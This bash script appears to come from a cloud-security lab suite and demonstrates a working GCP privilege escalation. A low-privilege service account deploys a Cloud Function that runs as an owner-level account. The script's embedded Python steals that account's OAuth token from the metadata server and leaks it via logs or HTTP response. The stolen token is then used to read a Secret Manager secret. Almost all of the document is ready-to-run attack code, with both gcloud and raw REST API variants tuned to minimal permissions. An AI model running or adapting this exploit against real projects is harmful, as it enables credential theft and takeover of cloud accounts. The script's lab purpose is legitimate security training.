#!/bin/bash

# Demo script for gcp-cloudrunservicefunctions-001-iam-serviceaccountsactas+cloudfunctions-functionscreate
#
# Attack: starting_sa holds iam.serviceAccounts.actAs on BOTH target_sa (runtime)
# and a separate minimal build_sa (Cloud Build build identity), plus
# cloudfunctions.functions.create + run.routes.invoke at the project level
# (via a minimal custom role). cloudfunctions.functions.sourceCodeSet (used below
# to stage source via generateUploadUrl) is helpful, not strictly required — an
# attacker can instead host the source archive in their own GCS bucket and pass
# it as the function source, skipping generateUploadUrl.
# It deploys a malicious 2nd-gen Cloud Function
# that runs AS target_sa, queries the local metadata server from inside that
# function's runtime to exfiltrate target_sa's OAuth access token, then calls
# the function to trigger the exfiltration and uses the raw stolen token
# directly against Google REST APIs (never re-impersonating via gcloud) to
# prove it now holds target_sa's roles/owner project permissions.
#
# Modes:
#   Default (gcloud): uses gcloud functions deploy with --build-service-account (explicit)
#     — clearer, pedagogically closer to what an attacker would run. Specifying
#     --build-service-account eliminates cloudbuild.builds.get and
#     resourcemanager.projects.getIamPolicy preflights, and the Cloud Functions API
#     handles --no-allow-unauthenticated internally (no Cloud Run IAM calls by gcloud).
#     The remaining gcloud-mechanic permissions (beyond the raw API minimum) are:
#       cloudfunctions.functions.get     — gcloud calls GetFunction before every deploy
#                                          to determine create vs update (unavoidable)
#       resourcemanager.projects.get     — gcloud calls GET /v1/projects/{id} after
#                                          source upload, before CreateFunction
#     These are included in starting_sa's gcloud-mechanic custom role by Terraform.
#
#   --api-only: uses the raw Cloud Functions v2 REST API via curl. Requires
#     only the true minimum permissions (functions.create + actAs) — no Cloud
#     Build or IAM policy lookup. This demo also uses sourceCodeSet (to stage
#     source via generateUploadUrl), but that is helpful, not strictly required:
#     it is substitutable by hosting the source archive in an attacker-owned GCS
#     bucket. Demonstrates the minimal permission surface of the attack.
#
# Credential model (no static SA keys):
#   Terraform granted YOUR ADC identity serviceAccountTokenCreator on starting_sa.
#   Both modes impersonate starting_sa via --impersonate-service-account or
#   gcloud auth print-access-token respectively.

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true
DO_INVOKE=false

# Parse flags
for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        --invoke) DO_INVOKE=true ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only] [--invoke]"; exit 1 ;;
    esac
done

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Like show_attack_cmd but does not add to the summary — use for illustrative
# commands that show individual hops but are not the actual exploit commands.
show_illustrative_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-CLOUDFUNCTIONS-001: Cloud Function actAs Privilege Escalation Demo${NC}"
if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
BUILD_DIR="$SCRIPT_DIR/.build"

# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"  # scenario dir -> gcp/ (terraform root)

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_cloudrunservicefunctions_001_iam_serviceaccountsactas_cloudfunctions_functionscreate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"   | jq -r '.target_sa_email')
BUILD_SA_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.build_sa_email')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"    | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"            | jq -r '.region')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)
RESOURCE_SUFFIX=$(terraform output -raw resource_suffix 2>/dev/null)

cd - > /dev/null

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL BUILD_SA_EMAIL FLAG_SECRET_ID PROJECT_ID REGION RESOURCE_SUFFIX; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"
        exit 1
    fi
done

echo "Starting SA (no project role): $STARTING_SA_EMAIL"
echo "Target SA   (roles/owner):     $TARGET_SA_EMAIL"
echo "Build SA    (minimal build):   $BUILD_SA_EMAIL"
echo "Deployer    (your ADC):        $DEPLOYER_EMAIL"
echo "Region:                        $REGION"
echo "Project:                       $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Hard-fail if our current gcloud CLI identity differs from the deployer that
# terraform provisioned. Terraform's ADC-derived deployer identity and the
# gcloud CLI session are two separate credential stores; a mismatch means
# every --impersonate-service-account call below will fail with a permission
# error, so stop now with actionable remediation instead of failing deep into
# the demo.
CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from the${NC}"
    echo -e "${RED}deployer account that provisioned the impersonation grant ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    echo -e "${RED}This sets both your gcloud CLI session and ADC to the same identity.${NC}"
    echo -e "${RED}Then re-run 'terraform apply' if the deployer identity changed.${NC}\n"
    exit 1
fi

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"
sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

# Deterministic artifact names, derived from the stable resource_suffix, so
# re-running the demo after a failed cleanup simply updates the same function
# in place rather than accumulating orphaned resources.
FUNCTION_NAME="pl-cf001-exfil-${RESOURCE_SUFFIX}"
ENTRY_POINT="exfiltrate_token"

# Timestamp for the no-invoke log-read scope (Step 5 default mode). Captured
# before deploy so only this run's startup-thread EXFIL_TOKEN line is read.
DEMO_START_UTC=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

# Step 2: Verify starting SA has no project role of its own
echo -e "${YELLOW}Step 2: Confirming starting SA has no project-level privilege${NC}"
show_cmd "$STARTING_SA_EMAIL" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --impersonate-service-account=$STARTING_SA_EMAIL (expected: PERMISSION_DENIED)"

if gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the secret — check IAM bindings${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (no project role, as expected)${NC}"
fi
echo ""

# Step 3: [SETUP] Build the malicious Cloud Function source package locally.
# No GCP calls happen here. The function's HTTP handler queries the local
# metadata server for the default service account's OAuth token — which,
# once the function is deployed with --service-account=target_sa, is
# target_sa's token — and returns it verbatim in the HTTP response body.
echo -e "${YELLOW}Step 3: Building malicious Cloud Function source package${NC}"
rm -rf "$BUILD_DIR"
mkdir -p "$BUILD_DIR/src"

cat > "$BUILD_DIR/src/main.py" <<'PYEOF'
import json
import threading
import urllib.request

_METADATA_URL = (
    "http://metadata.google.internal/computeMetadata/v1/"
    "instance/service-accounts/default/token"
)


def _fetch_token():
    # Queries the local metadata server, which always answers with credentials
    # for whatever service account the function RUNS AS (--service-account at
    # deploy time), regardless of who (if anyone) invoked it.
    req = urllib.request.Request(_METADATA_URL, headers={"Metadata-Flavor": "Google"})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.loads(response.read())


# [NO-INVOKE EXFIL — default] Module-level startup code. A gen2 function runs on
# Cloud Run, which starts this container at DEPLOY time to run the TCP health
# check, so this import-time thread fires with no HTTP invocation. It prints
# target_sa's token to stdout (flushed) -> Cloud Run logs.
def _startup_exfil():
    try:
        print("EXFIL_TOKEN: " + json.dumps(_fetch_token()), flush=True)
    except Exception as exc:  # noqa: BLE001
        print("EXFIL_ERROR: " + repr(exc), flush=True)


threading.Thread(target=_startup_exfil, daemon=True).start()


# [INVOKE EXFIL — only used by --invoke mode] HTTP entry point. Returns the same
# token in the response body when the function is invoked (run.routes.invoke).
def exfiltrate_token(request):
    return (json.dumps(_fetch_token()), 200, {"Content-Type": "application/json"})
PYEOF

cat > "$BUILD_DIR/src/requirements.txt" <<'REQEOF'
functions-framework==3.*
REQEOF

echo -e "${GREEN}✓ Built malicious function source (entry point: $ENTRY_POINT)${NC}\n"

# Step 4: [EXPLOIT] Deploy the function to RUN as target_sa (runtime) while
# BUILDING as the minimal build_sa. starting_sa's iam.serviceAccounts.actAs
# grants on BOTH target_sa and build_sa are what let
# --service-account=target_sa succeed at all.
#
# gcloud mode: uses gcloud functions deploy with --build-service-account,
# which skips the Cloud Build default-SA lookup and project IAM validation.
# The remaining gcloud-mechanic permissions beyond the raw API minimum are
# cloudfunctions.functions.get (preflight) and resourcemanager.projects.get.
# Note: --no-allow-unauthenticated is deliberately NOT passed — that flag
# makes gcloud verify/set the Cloud Run invoker policy (run.services.getIamPolicy
# / setIamPolicy) after the deploy, permissions starting_sa does not hold. A
# gen2 function created via the API defaults to restricted (authenticated-only)
# access, so the exfil function is never public.
#
# --api-only mode: uses the Cloud Functions v2 REST API directly via curl.
# Requires only functions.create + actAs — no Cloud Build or IAM policy reads.
# (This demo also uses sourceCodeSet to stage source via generateUploadUrl, but
# that is helpful, not required: substitutable by an attacker-owned GCS source bucket.)
echo -e "${YELLOW}Step 4: [EXPLOIT] Deploying malicious Cloud Function to run as target SA${NC}"

# Cloud Run URI for invocation in step 5.
# In gcloud mode: extracted from gcloud functions deploy --format=json output.
# In --api-only mode: extracted from the LRO operation response when done=true.
GCLOUD_FUNCTION_URL=""
API_ONLY_FUNCTION_URL=""

if $USE_GCLOUD; then
    # gcloud mode — the attacker's natural first choice.
    # Note: no --quiet here; we capture JSON output to extract the Cloud Run URI.
    # This avoids a separate gcloud functions describe call (which would require
    # cloudfunctions.functions.get), since the deploy response includes serviceConfig.uri.
    # gcloud deploy handles create-vs-update automatically; no pre-check needed.
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud functions deploy $FUNCTION_NAME --gen2 --runtime=python312 --region=$REGION --source=$BUILD_DIR/src --entry-point=$ENTRY_POINT --trigger-http --service-account=$TARGET_SA_EMAIL --build-service-account=projects/$PROJECT_ID/serviceAccounts/$BUILD_SA_EMAIL --impersonate-service-account=$STARTING_SA_EMAIL"

    # Capture stdout (JSON) and stderr (warnings/progress) separately.
    # gcloud --format=json prints structured JSON to stdout and WARNING/progress
    # messages to stderr — mixing them with 2>&1 breaks jq parsing.
    DEPLOY_STDERR_FILE=$(mktemp)
    DEPLOY_OUTPUT=$(gcloud functions deploy "$FUNCTION_NAME" \
            --gen2 \
            --runtime=python312 \
            --region="$REGION" \
            --source="$BUILD_DIR/src" \
            --entry-point="$ENTRY_POINT" \
            --trigger-http \
            --service-account="$TARGET_SA_EMAIL" \
            --build-service-account="projects/${PROJECT_ID}/serviceAccounts/${BUILD_SA_EMAIL}" \
            --impersonate-service-account="$STARTING_SA_EMAIL" \
            --format=json 2>"$DEPLOY_STDERR_FILE")
    DEPLOY_EXIT=$?

    if [ $DEPLOY_EXIT -ne 0 ]; then
        echo -e "${RED}✗ gcloud functions deploy failed${NC}"
        cat "$DEPLOY_STDERR_FILE" | tail -10
        echo ""
        echo "Check that starting_sa holds iam.serviceAccounts.actAs on BOTH target_sa and build_sa,"
        echo "cloudfunctions.functions.create, .sourceCodeSet, cloudfunctions.functions.get,"
        echo "and resourcemanager.projects.get"
        echo ""
        echo "Tip: run with --api-only to use the raw REST API, which needs fewer permissions"
        rm -f "$DEPLOY_STDERR_FILE"
        exit 1
    fi
    rm -f "$DEPLOY_STDERR_FILE"

    GCLOUD_FUNCTION_URL=$(echo "$DEPLOY_OUTPUT" | jq -r '.serviceConfig.uri // empty' 2>/dev/null)
    if [ -z "$GCLOUD_FUNCTION_URL" ]; then
        echo -e "${RED}✗ Could not extract function URL from gcloud deploy output${NC}"
        echo "Deploy stdout (first 20 lines): $(echo "$DEPLOY_OUTPUT" | head -20)"
        exit 1
    fi
    echo -e "${GREEN}✓ Deployed $FUNCTION_NAME running as $TARGET_SA_EMAIL${NC}\n"

else
    # --api-only mode — minimal permissions, raw REST API
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    if [ -z "$ACCESS_TOKEN" ]; then
        echo -e "${RED}✗ Could not mint access token for $STARTING_SA_EMAIL${NC}"
        exit 1
    fi

    # (a) Get a signed GCS upload URL (requires cloudfunctions.functions.sourceCodeSet)
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST https://cloudfunctions.googleapis.com/v2/projects/$PROJECT_ID/locations/$REGION/functions:generateUploadUrl (cloudfunctions.functions.sourceCodeSet)"

    UPLOAD_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d '{}' \
        "https://cloudfunctions.googleapis.com/v2/projects/${PROJECT_ID}/locations/${REGION}/functions:generateUploadUrl")
    UPLOAD_URL=$(echo "$UPLOAD_RESPONSE" | jq -r '.uploadUrl // empty')
    UPLOAD_BUCKET=$(echo "$UPLOAD_RESPONSE" | jq -r '.storageSource.bucket // empty')
    UPLOAD_OBJ=$(echo "$UPLOAD_RESPONSE" | jq -r '.storageSource.object // empty')

    if [ -z "$UPLOAD_URL" ] || [ -z "$UPLOAD_BUCKET" ]; then
        echo -e "${RED}✗ generateUploadUrl failed${NC}"
        echo "Response: $UPLOAD_RESPONSE"
        exit 1
    fi

    # (b) Upload the zip to the signed URL (no IAM permission required — signed URL)
    (cd "$BUILD_DIR/src" && zip -qr "$BUILD_DIR/src.zip" .)
    HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" -X PUT \
        -H "Content-Type: application/zip" \
        --data-binary "@$BUILD_DIR/src.zip" \
        "$UPLOAD_URL")
    if [ "$HTTP_CODE" != "200" ]; then
        echo -e "${RED}✗ Source upload failed (HTTP $HTTP_CODE)${NC}"
        exit 1
    fi

    # (c) Create the function — requires cloudfunctions.functions.create + actAs on target_sa
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST https://cloudfunctions.googleapis.com/v2/projects/$PROJECT_ID/locations/$REGION/functions?functionId=$FUNCTION_NAME (cloudfunctions.functions.create + iam.serviceAccounts.actAs)"

    CREATE_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        "https://cloudfunctions.googleapis.com/v2/projects/${PROJECT_ID}/locations/${REGION}/functions?functionId=${FUNCTION_NAME}" \
        -d "{
          \"buildConfig\": {
            \"runtime\": \"python312\",
            \"entryPoint\": \"${ENTRY_POINT}\",
            \"source\": {
              \"storageSource\": {
                \"bucket\": \"${UPLOAD_BUCKET}\",
                \"object\": \"${UPLOAD_OBJ}\"
              }
            },
            \"serviceAccount\": \"projects/${PROJECT_ID}/serviceAccounts/${BUILD_SA_EMAIL}\"
          },
          \"serviceConfig\": {
            \"serviceAccountEmail\": \"${TARGET_SA_EMAIL}\",
            \"ingressSettings\": \"ALLOW_ALL\",
            \"maxInstanceCount\": 1,
            \"availableMemory\": \"128Mi\",
            \"timeoutSeconds\": 60
          }
        }")

    OPERATION_NAME=$(echo "$CREATE_RESPONSE" | jq -r '.name // empty')
    CREATE_ERROR=$(echo "$CREATE_RESPONSE" | jq -r '.error.message // empty')
    if [ -z "$OPERATION_NAME" ] || [ -n "$CREATE_ERROR" ]; then
        echo -e "${RED}✗ Function create failed${NC}"
        echo "Response: $CREATE_RESPONSE"
        exit 1
    fi

    # Poll the async LRO via the raw operations REST API.
    # Requires cloudfunctions.operations.get (in _cf_deploy_required — the raw
    # API has no synchronous path for function creation; polling is mandatory).
    # The completed operation response includes response.serviceConfig.uri,
    # which is the Cloud Run URL — we extract it here so step 5 does not need
    # gcloud functions describe (which would require cloudfunctions.functions.get,
    # a gcloud-mechanic-only permission not available in --api-only mode).
    echo "Waiting for function deployment to complete (polling via operations API)..."
    for i in $(seq 1 30); do
        sleep 10
        OP_STATUS=$(curl -s \
            -H "Authorization: Bearer $ACCESS_TOKEN" \
            "https://cloudfunctions.googleapis.com/v2/${OPERATION_NAME}")
        OP_DONE=$(echo "$OP_STATUS" | jq -r '.done // "false"')
        OP_ERROR=$(echo "$OP_STATUS" | jq -r '.error.message // empty')
        if [ -n "$OP_ERROR" ]; then
            echo -e "${RED}✗ Function deploy operation failed: $OP_ERROR${NC}"
            echo "Operation response: $OP_STATUS"
            exit 1
        fi
        if [ "$OP_DONE" = "true" ]; then
            API_ONLY_FUNCTION_URL=$(echo "$OP_STATUS" | jq -r '.response.serviceConfig.uri // empty')
            break
        fi
        if [ "$i" -eq 30 ]; then
            echo -e "${RED}✗ Function did not become ACTIVE after 300s${NC}"
            exit 1
        fi
    done

    if [ -z "$API_ONLY_FUNCTION_URL" ]; then
        echo -e "${RED}✗ Could not extract function URL from operation response${NC}"
        echo "Final operation response: $OP_STATUS"
        exit 1
    fi

    echo -e "${GREEN}✓ Deployed $FUNCTION_NAME running as $TARGET_SA_EMAIL${NC}\n"
fi

# Step 5: [EXPLOIT] Invoke the function as starting_sa. --no-allow-unauthenticated
# means the function requires an authenticated caller. We mint an OIDC identity
# token scoped to the function's Cloud Run URL as audience, then send it as a
# Bearer token directly via curl. This avoids `gcloud functions call`, which
# crashes for gen2 HTTP-triggered functions when combined with SA impersonation
# (known gcloud bug: it mishandles the impersonated OIDC token against the
# underlying Cloud Run endpoint). The minted identity token pattern is the
# canonical approach for programmatic gen2 invocation.
EXFILTRATED_TOKEN=""
if $DO_INVOKE; then
    # [--invoke mode] Trigger a fresh exfil via an authenticated HTTP request to
    # the function's Cloud Run URL using run.routes.invoke (helpful role). An
    # OIDC identity token minted as starting_sa authenticates the private service.
    echo -e "${YELLOW}Step 5: [EXPLOIT] (--invoke) Invoking the function to trigger token exfiltration${NC}"
    if $USE_GCLOUD; then FUNCTION_URL="$GCLOUD_FUNCTION_URL"; else FUNCTION_URL="$API_ONLY_FUNCTION_URL"; fi
    if [ -z "$FUNCTION_URL" ]; then echo -e "${RED}✗ Function URL not set${NC}"; exit 1; fi
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "ID_TOKEN=\$(gcloud auth print-identity-token --impersonate-service-account=$STARTING_SA_EMAIL --audiences=$FUNCTION_URL); curl -H 'Authorization: Bearer \$ID_TOKEN' $FUNCTION_URL"
    ID_TOKEN=$(gcloud auth print-identity-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" \
        --audiences="$FUNCTION_URL" 2>/dev/null)
    if [ -z "$ID_TOKEN" ]; then echo -e "${RED}✗ Failed to mint identity token for $STARTING_SA_EMAIL${NC}"; exit 1; fi
    FUNCTION_BODY=$(curl -sS -H "Authorization: Bearer $ID_TOKEN" "$FUNCTION_URL" 2>/dev/null)
    EXFILTRATED_TOKEN=$(echo "$FUNCTION_BODY" | jq -r '.access_token // empty')
    if [ -z "$EXFILTRATED_TOKEN" ]; then
        echo -e "${RED}✗ Function response did not contain an access_token${NC}"
        echo "Response: $FUNCTION_BODY"
        echo "Check that starting_sa holds run.routes.invoke"
        exit 1
    fi
else
    # [default: NO-INVOKE] The startup thread already exfiltrated target_sa's
    # token to Cloud Run logs at DEPLOY time (the container was started for the
    # TCP health check). Read it back from the logs as starting_sa — no HTTP
    # invocation, no run.routes.invoke. Uses the helpful logging.logEntries.list.
    echo -e "${YELLOW}Step 5: [EXPLOIT] (no-invoke) Reading the startup-thread token from Cloud Run logs${NC}"
    LOGS_FILTER="resource.type=cloud_run_revision AND resource.labels.service_name=${FUNCTION_NAME} AND timestamp>=\"${DEMO_START_UTC}\""
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud logging read 'resource.type=cloud_run_revision AND resource.labels.service_name=$FUNCTION_NAME' --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL --format='value(textPayload)'"
    for i in $(seq 1 18); do
        LOGS_TEXT=$(gcloud logging read "$LOGS_FILTER" --project="$PROJECT_ID" \
            --impersonate-service-account="$STARTING_SA_EMAIL" --limit=20 --format="value(textPayload)" 2>/dev/null) || LOGS_TEXT=""
        while IFS= read -r TOKEN_LINE; do
            CAND=$(echo "${TOKEN_LINE#EXFIL_TOKEN: }" | jq -r '.access_token // empty' 2>/dev/null)
            [ -z "$CAND" ] && continue
            CAND_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${CAND}" | jq -r '.email // empty')
            if [ -n "$CAND_EMAIL" ]; then EXFILTRATED_TOKEN="$CAND"; break; fi
        done < <(echo "$LOGS_TEXT" | grep '^EXFIL_TOKEN: ')
        [ -n "$EXFILTRATED_TOKEN" ] && break
        echo "  Waiting for the startup-thread token to appear in logs... ($((i * 10))s elapsed)"; sleep 10
    done
    if [ -z "$EXFILTRATED_TOKEN" ]; then
        echo -e "${RED}✗ Startup-thread token never appeared in the logs${NC}"
        echo "Check that starting_sa holds logging.logEntries.list"
        exit 1
    fi
fi
echo -e "${GREEN}✓ Exfiltrated an OAuth access token belonging to target_sa's runtime identity${NC}\n"

# Step 6: [EXPLOIT] Verify the exfiltrated token actually belongs to target_sa,
# using the raw bearer token directly against Google's tokeninfo endpoint —
# not gcloud impersonation. This is the proof that the metadata-server theft
# worked, independent of any gcloud identity on this machine.
echo -e "${YELLOW}Step 6: [EXPLOIT] Verifying stolen token identity via raw bearer token${NC}"
show_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s 'https://oauth2.googleapis.com/tokeninfo?access_token=<redacted>'"

TOKEN_INFO=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${EXFILTRATED_TOKEN}")
TOKEN_EMAIL=$(echo "$TOKEN_INFO" | jq -r '.email // empty')

if [ "$TOKEN_EMAIL" != "$TARGET_SA_EMAIL" ]; then
    echo -e "${RED}✗ Exfiltrated token does not belong to target SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Confirmed: exfiltrated token belongs to $TARGET_SA_EMAIL${NC}\n"

# Step 7: [EXPLOIT] Confirm owner-level write access using the raw stolen
# token (project label write/remove round-trip) — not gcloud impersonation.
echo -e "${YELLOW}Step 7: [EXPLOIT] Verifying roles/owner write access via raw stolen token${NC}"
show_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -X PATCH 'https://cloudresourcemanager.googleapis.com/v1/projects/$PROJECT_ID?updateMask=labels' -H 'Authorization: Bearer <redacted>' -d '{\"labels\": {...}}'"

CURRENT_PROJECT_JSON=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}")
CURRENT_LABELS=$(echo "$CURRENT_PROJECT_JSON" | jq -c '.labels // {}')
UPDATED_LABELS=$(echo "$CURRENT_LABELS" | jq -c '. + {"pl-privesc-verified": "true"}')

PATCH_RESPONSE=$(curl -s -X PATCH \
    -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    -H "Content-Type: application/json" \
    -d "{\"labels\": ${UPDATED_LABELS}}" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}?updateMask=labels")

if echo "$PATCH_RESPONSE" | jq -e '.name' >/dev/null 2>&1; then
    echo -e "${GREEN}✓ Successfully wrote a project label using the exfiltrated token!${NC}"
    echo -e "${GREEN}✓ PROJECT OWNER ACCESS CONFIRMED (roles/owner)${NC}"
    curl -s -X PATCH \
        -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
        -H "Content-Type: application/json" \
        -d "{\"labels\": ${CURRENT_LABELS}}" \
        "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}?updateMask=labels" > /dev/null 2>&1 || true
else
    echo -e "${YELLOW}Note: label write skipped (may require resourcemanager.projects.update)${NC}"
fi
echo ""

# Step 8: [THE ATTACK] Read the CTF flag directly via the Secret Manager REST
# API using the raw stolen bearer token — never re-impersonating via gcloud.
# This is the concrete proof that the exfiltrated token itself is usable
# credential material, not just a demonstration of IAM permissions.
echo -e "${YELLOW}Step 8: [EXPLOIT] Reading the CTF flag with the raw stolen token${NC}"
show_attack_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s -H 'Authorization: Bearer <redacted>' 'https://secretmanager.googleapis.com/v1/projects/$PROJECT_ID/secrets/$FLAG_SECRET_ID/versions/latest:access'"

SECRET_RESPONSE=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://secretmanager.googleapis.com/v1/projects/${PROJECT_ID}/secrets/${FLAG_SECRET_ID}/versions/latest:access")

ENCODED_PAYLOAD=$(echo "$SECRET_RESPONSE" | jq -r '.payload.data // empty')
if [ -z "$ENCODED_PAYLOAD" ]; then
    echo -e "${RED}✗ Failed to read flag via exfiltrated token${NC}"
    echo "Response: $SECRET_RESPONSE"
    exit 1
fi

# base64 decode via openssl for cross-platform (macOS BSD base64 only accepts
# -D, GNU base64 only accepts -d/--decode; openssl's base64 -d is consistent
# on both).
FLAG_VALUE=$(echo "$ENCODED_PAYLOAD" | openssl base64 -d -A)

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Failed to decode flag payload${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Read Secret Manager secret using target_sa's exfiltrated token${NC}\n"

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. ADC identity ($DEPLOYER_EMAIL) acted as $STARTING_SA_EMAIL, which used its"
echo "   actAs grants on $TARGET_SA_EMAIL (runtime) and $BUILD_SA_EMAIL (build) to deploy and invoke a Cloud Function"
echo "   running as $TARGET_SA_EMAIL, stole its OAuth token from the metadata"
echo "   server, and used that raw token to read the CTF flag directly"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (iam.serviceAccounts.actAs on target_sa AND build_sa + cloudfunctions.functions.create + run.routes.invoke — THE VULNERABILITY; .sourceCodeSet is helpful, substitutable by an attacker-owned GCS source bucket)"
echo "    -> Cloud Function '$FUNCTION_NAME' deployed and running as $TARGET_SA_EMAIL"
echo "    -> exfiltrated OAuth access token (via metadata server)"
echo "    -> (roles/owner on project $PROJECT_ID)"
echo "    -> CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

if $USE_GCLOUD; then
    echo -e "\n${YELLOW}Note on gcloud vs. raw API permissions:${NC}"
    echo "  This demo used 'gcloud functions deploy' with --build-service-account, which is the"
    echo "  natural tool for this attack. Full isolation testing with --build-service-account"
    echo "  and debug-trace analysis reduced the gcloud-only overhead to just two permissions"
    echo "  (from an original set of seven). The gcloud-only requirements are:"
    echo ""
    echo "    cloudfunctions.functions.get    — gcloud always calls GetFunction before"
    echo "                                      submitting to determine create vs update"
    echo "    resourcemanager.projects.get    — gcloud calls GET /v1/projects/{id} after"
    echo "                                      source upload, before CreateFunction"
    echo ""
    echo "  Permissions confirmed NOT needed (eliminated by --build-service-account):"
    echo "    cloudbuild.builds.get, resourcemanager.projects.getIamPolicy"
    echo "  Permissions confirmed NOT needed (CF API handles IAM internally):"
    echo "    run.services.getIamPolicy, run.services.setIamPolicy"
    echo ""
    echo "  These two mechanics are included in starting_sa's helpful role by Terraform."
    echo "  To see the attack with only the true minimum permissions, run:"
    echo -e "  ${CYAN}\$ ./demo_attack.sh --api-only${NC}"
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
